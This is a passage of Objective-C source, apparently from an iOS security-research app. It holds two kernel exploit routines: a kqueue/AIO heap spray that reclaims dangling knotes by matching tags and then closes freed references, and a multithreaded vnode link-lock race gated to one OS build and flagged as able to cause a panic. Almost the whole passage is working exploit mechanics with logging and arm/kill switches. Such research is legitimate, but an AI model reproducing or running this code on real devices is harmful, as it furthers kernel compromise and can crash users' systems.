    p205_log([NSString stringWithFormat:@"[pool] collected %d distinct W targets (eagainHits=%d). Starting churn-burst + witness waves...", nPool, eagainHits]);
    if (nPool == 0) {
        p205_log(@"[pool] Zero pool targets — clean exit (no knotes leaked).");
        close(file); free(rbuf); free(occ);
        if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
        return @"p205h v7: clean hunt, no knotes leaked (safe to close app).";
    }

    enum { WAVE = 8, MAXW = 50 };
    struct aiocb *rcbs = calloc(WAVE * MAXW, sizeof(struct aiocb));
    uint64_t rtag[WAVE * MAXW];
    int reclaimedFd[16]; uint64_t reclaimedX[16]; int reclaimedPoolIdx[16]; int nReclaimed = 0;
    BOOL claimedW[16]; for (int i = 0; i < 16; i++) claimedW[i] = NO;
    int extraWaveHolds[128]; int nExtraWaveHolds = 0;

    for (int wave = 0; wave < MAXW && nReclaimed < 12; wave++) {
        p205_pin(wave < 35 ? 7 : 3);
        /* Tight no-sleep SIGEV_NONE in-type churn burst to stir magazine beyond top-8 slots (original PoC mechanics). */
        p205_tight_none_churn(file, rbuf, 120);

        int wfd[WAVE]; for (int w = 0; w < WAVE; w++) wfd[w] = -1;
        int okWave = 0;
        for (int w = 0; w < WAVE; w++) {
            int idx = wave * WAVE + w;
            wfd[w] = kqueue();
            if (wfd[w] < 0) continue;
            uint64_t tag = 0xD205F7000000ULL | ((uint64_t)wave << 8) | (uint64_t)w;
            rtag[idx] = tag;
            p205_fill_file_cb(&rcbs[idx], file, rbuf, 16, SIGEV_KEVENT, wfd[w], tag);
            if (p205_do_aio_read(&rcbs[idx]) == 0) okWave++;
        }
        usleep(5000);

        int matchedThisWave = 0;
        BOOL wfdUsed[WAVE]; for (int w = 0; w < WAVE; w++) wfdUsed[w] = NO;
        for (int w = 0; w < WAVE; w++) {
            if (wfd[w] < 0) continue;
            uint64_t tS[16], tU[16];
            int nn = p205_harvest_sdata(wfd[w], tS, tU, 16, NULL);
            for (int j = 0; j < nn; j++) {
                for (int pi = 0; pi < nPool; pi++) {
                    if (!claimedW[pi] && tS[j] == poolW[pi] && tU[j] == rtag[wave * WAVE + w] && nReclaimed < 12) {
                        claimedW[pi] = YES;
                        reclaimedFd[nReclaimed] = wfd[w];
                        reclaimedX[nReclaimed] = poolW[pi];
                        reclaimedPoolIdx[nReclaimed] = pi;
                        nReclaimed++;
                        matchedThisWave++;
                        wfdUsed[w] = YES;
                        p205_log([NSString stringWithFormat:@"[MATCH] wave=%d w=%d rkqFd=%d reclaimed W[%d]=0x%llx (tag matched)! keep=%d", wave, w, wfd[w], pi, (unsigned long long)poolW[pi], poolKeep[pi]]);
                        break;
                    }
                }
            }
        }

        if (wave == 0 || wave % 5 == 4 || matchedThisWave > 0) {
            uint64_t sampleS = 0;
            for (int w = 0; w < WAVE && !sampleS; w++) if (wfd[w] >= 0) {
                uint64_t tS[4]; int nn = p205_harvest_sdata(wfd[w], tS, NULL, 4, NULL);
                if (nn > 0) sampleS = tS[0];
            }
            p205_log([NSString stringWithFormat:@"[R-wave %d] sprayOk=%d matched=%d cumReclaimed=%d/%d sampleSdata=0x%llx", wave, okWave, matchedThisWave, nReclaimed, nPool, (unsigned long long)sampleS]);
        }

        for (int w = 0; w < WAVE; w++) {
            if (wfd[w] < 0 || wfdUsed[w]) continue;
            uint64_t tS[16];
            int nn = p205_harvest_sdata(wfd[w], tS, NULL, 16, NULL);
            int inPool = 0;
            for (int j = 0; j < nn; j++) for (int pi = 0; pi < nPool; pi++) if (tS[j] == poolW[pi]) inPool = 1;
            if (inPool) { if (nExtraWaveHolds < 128) extraWaveHolds[nExtraWaveHolds++] = wfd[w]; continue; }
            int totK = 0; p205_harvest_sdata(wfd[w], NULL, NULL, 0, &totK);
            if (totK == 0) close(wfd[w]);
            else {
                struct kevent tk[16]; struct timespec t0 = {0,0};
                (void)kevent(wfd[w], NULL, 0, tk, 16, &t0);
                int totAfter = 0; p205_harvest_sdata(wfd[w], NULL, NULL, 0, &totAfter);
                if (totAfter == 0) close(wfd[w]);
                else if (nExtraWaveHolds < 128) extraWaveHolds[nExtraWaveHolds++] = wfd[w];
            }
        }
    }

    int survivedPuts = 0;
    for (int i = 0; i < nReclaimed; i++) {
        int pi = reclaimedPoolIdx[i];
        int kfd = poolKeep[pi];
        if (kfd < 0) continue;
        int cntW = p205h_count_sdata(kfd, reclaimedX[i]);
        p205_log([NSString stringWithFormat:@"[PUT %d] close(keep=%d) for reclaimed X=0x%llx (keepHasX knotes=%d, reclaimFd=%d open)...", i, kfd, (unsigned long long)reclaimedX[i], cntW, reclaimedFd[i]]);
        close(kfd);
        poolKeep[pi] = -1;
        survivedPuts++;
        p205_log([NSString stringWithFormat:@"[PUT %d] SURVIVED close(keep) on reclaimed X=0x%llx.", i, (unsigned long long)reclaimedX[i]]);
    }

    int remUnmatched = 0;
    for (int i = 0; i < nPool; i++) if (poolKeep[i] >= 0) remUnmatched++;
    for (int e = 0; e < 96; e++) if (extraHoldFds[e] >= 0) remUnmatched++;
    p205_log([NSString stringWithFormat:@"[SUMMARY] SURVIVED single-put close on %d reclaimed targets (reclaim kqueues held open). Remaining unreclaimed dangling keep fds held open: %d. Process HELD OPEN — pull p205h_log.txt BEFORE force-quit. hasKread=NO.", survivedPuts, remUnmatched]);
    p205h_start_hold();
    if (lfd >= 0) { close(lfd); g_p205_lfd = -1; }
    return [NSString stringWithFormat:@"p205h v7: reclaimed=%d survivedPuts=%d remUnreclaimedHeld=%d — pull log before force-quit.", nReclaimed, survivedPuts, remUnmatched];
}


+ (NSString *)tapVnodeLink {
    static BOOL s_p211_ran = NO;
    if (s_p211_ran) return @"p211: already ran this process — force-quit to reset (log preserved).";
    s_p211_ran = YES;

    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"/tmp";
    NSString *lp = [docs stringByAppendingPathComponent:@"p211_vnode_log.txt"];
    int lfd = open(lp.fileSystemRepresentation, O_CREAT | O_TRUNC | O_WRONLY, 0644);
    g_p205_lfd = lfd;
    int dirfd = open(docs.fileSystemRepresentation, O_RDONLY);
    if (dirfd >= 0) { fsync(dirfd); close(dirfd); }

    NSString *osver = [LabDeviceProfile osversion] ?: @"?";
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL killSw = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p211_noarm.txt"]];
    BOOL arm = !killSw && [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p211_arm.txt"]];

    p205_log([NSString stringWithFormat:@"=== p211 session %@ BUILD p211-vnode-linklock-v1 ===", LabLocalMilitaryNow() ?: @"?"]);
    p205_log([NSString stringWithFormat:@"machine %@ os %@ killSw=%d arm=%d hasKread=NO (vnode link-lock candidate 132409/132439 — fix marker absent on 23F77)", [LabDeviceProfile machine] ?: @"?", osver, (int)killSw, (int)arm]);

    NSString *subdir = [docs stringByAppendingPathComponent:@"p211_vl"];
    [fm createDirectoryAtPath:subdir withIntermediateDirectories:YES attributes:nil error:nil];
    strlcpy(g_p211_cdir, subdir.fileSystemRepresentation, sizeof g_p211_cdir);

    for (NSString *fn in [fm contentsOfDirectoryAtPath:subdir error:nil] ?: @[]) {
        [fm removeItemAtPath:[subdir stringByAppendingPathComponent:fn] error:nil];
    }

    int mkOk = 0, linkOk = 0, linkEperm = 0, firstLinkErr = 0;
    for (int i = 0; i < 32; i++) {
        char p[512]; snprintf(p, sizeof p, "%s/f%03d", g_p211_cdir, i);
        int fd = open(p, O_CREAT | O_RDWR | O_TRUNC, 0600);
        if (fd >= 0) { (void)write(fd, "x", 1); close(fd); mkOk++; }
    }
    for (int i = 0; i < 32; i++) {
        char a[512], b[512];
        snprintf(a, sizeof a, "%s/f%03d", g_p211_cdir, i);
        snprintf(b, sizeof b, "%s/t%03d", g_p211_cdir, i);
        if (link(a, b) == 0) linkOk++;
        else { int e = errno; if (!firstLinkErr) firstLinkErr = e; if (e == EPERM || e == EACCES) linkEperm++; }
    }
    p211_getattr(g_p211_cdir);
    p205_log([NSString stringWithFormat:@"[S0] files=%d linkOk=%d linkEPERM=%d firstLinkErr=%d (%s)", mkOk, linkOk, linkEperm, firstLinkErr, strerror(firstLinkErr)]);

    for (int i = 0; i < 32; i++) { char b[512]; snprintf(b, sizeof b, "%s/t%03d", g_p211_cdir, i); unlink(b); }
    for (int i = 0; i < 32; i++) { char p[512]; snprintf(p, sizeof p, "%s/f%03d", g_p211_cdir, i); unlink(p); }

    if (!arm || killSw || linkOk == 0 || linkEperm > 0) {
        p205_log(linkOk == 0
                 ? @"[S0] VERDICT: link(2) denied in app container -> vnode link-lock unreachable here. Clean close."
                 : @"[S0] link(2) reachable in own Documents. Unarmed stop (create p211_arm.txt + force-quit for armed 20s race on 23F77).");
        close(lfd); g_p205_lfd = -1;
        return linkOk == 0 ? @"p211: link() denied by sandbox (clean stop)" : @"p211 unarmed OK — create p211_arm.txt + force-quit to arm 23F77 race";
    }

    if (![osver isEqualToString:@"23F77"]) {
        p205_log([NSString stringWithFormat:@"[gate] osversion=%@ != 23F77 — race skipped on non-target SKU.", osver]);
        close(lfd); g_p205_lfd = -1;
        return @"p211: non-23F77 SKU — race skipped safely";
    }

    for (int i = 0; i < 256; i++) {
        char p[512]; snprintf(p, sizeof p, "%s/f%03d", g_p211_cdir, i);
        int fd = open(p, O_CREAT | O_RDWR | O_TRUNC, 0600);
        if (fd >= 0) { (void)write(fd, "v", 1); close(fd); }
    }
    p205_log(@"[ARM] 256 own files seeded — starting 6 racer threads for 20s window (PANIC-POSSIBLE; pull .ips after panic).");

    enum { NTH = 6 };
    pthread_t ths[NTH];
    for (long i = 0; i < NTH; i++) { ths[i] = NULL; pthread_create(&ths[i], NULL, p211_racer_thread, (void *)i); }

    uint64_t startMs = (uint64_t)([[NSDate date] timeIntervalSince1970] * 1000.0);
    int hb = 0;
    while ((uint64_t)([[NSDate date] timeIntervalSince1970] * 1000.0) - startMs < 20000) {
        if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p211_stop.txt"]]) {
            p205_log(@"[stop] p211_stop.txt seen — stopping cleanly.");
            break;
        }
        for (int i = 0; i < 256; i++) {
            char p[512]; snprintf(p, sizeof p, "%s/f%03d", g_p211_cdir, i);
            struct stat st;
            if (stat(p, &st) != 0) {
                int fd = open(p, O_CREAT | O_RDWR, 0600);
                if (fd >= 0) close(fd);
            }
        }
        usleep(500000);
        hb++;
        p205_log([NSString stringWithFormat:@"[hb %d] t~%dms ops=%llu running...", hb, hb * 500, (unsigned long long)g_p211_ops]);
    }
    g_p211_stop = 1;
    for (int i = 0; i < NTH; i++) if (ths[i]) pthread_join(ths[i], NULL);
    p205_log([NSString stringWithFormat:@"[DONE] SURVIVED vnode link-lock window (ops=%llu, no kernel panic). hasKread=NO.", (unsigned long long)g_p211_ops]);
    close(lfd); g_p205_lfd = -1;
    return [NSString stringWithFormat:@"p211: SURVIVED race window (ops=%llu, no panic). Log p211_vnode_log.txt.", (unsigned long long)g_p211_ops];
}

@end
